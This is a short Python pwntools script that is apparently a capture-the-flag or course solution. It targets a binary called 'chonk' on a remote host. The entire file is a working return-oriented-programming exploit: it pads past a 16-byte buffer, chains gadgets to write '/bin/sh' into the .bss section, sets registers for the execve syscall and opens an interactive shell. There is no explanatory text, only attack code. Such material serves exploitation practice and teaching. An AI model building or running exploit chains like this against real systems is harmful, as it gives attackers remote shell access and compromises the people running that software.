from pwn import *

host = "6447.lol"
port = "7001"
local = "./chonk"

p = remote(host, port)
# p = process(local)

pop_rdi = 0x4788b3
pop_rsi = 0x477e3d
mov_rdi_rcx = 0x469216
pop_rax = 0x4213eb
pop_rbx = 0x471b37
mov_rdx_rbx_syscall = 0x41f78b
ret = 0x44d384

pop_rcx = 0x4125c2

binsh = b"/bin/sh\x00"
bss_addr = 0x4abac0

exploit = b'a' * 16
exploit += p64(pop_rdi)
exploit += p64(bss_addr)
exploit += p64(pop_rcx)
exploit += b"/bin/sh\x00"
exploit += p64(mov_rdi_rcx)

exploit += p64(pop_rdi)
exploit += p64(bss_addr)

exploit += p64(pop_rsi)
exploit += p64(0)
exploit += p64(pop_rax)
exploit += p64(0x3b)
exploit += p64(pop_rbx)
exploit += p64(0)
exploit += p64(mov_rdx_rbx_syscall)

pause()
p.sendline(exploit)
p.interactive()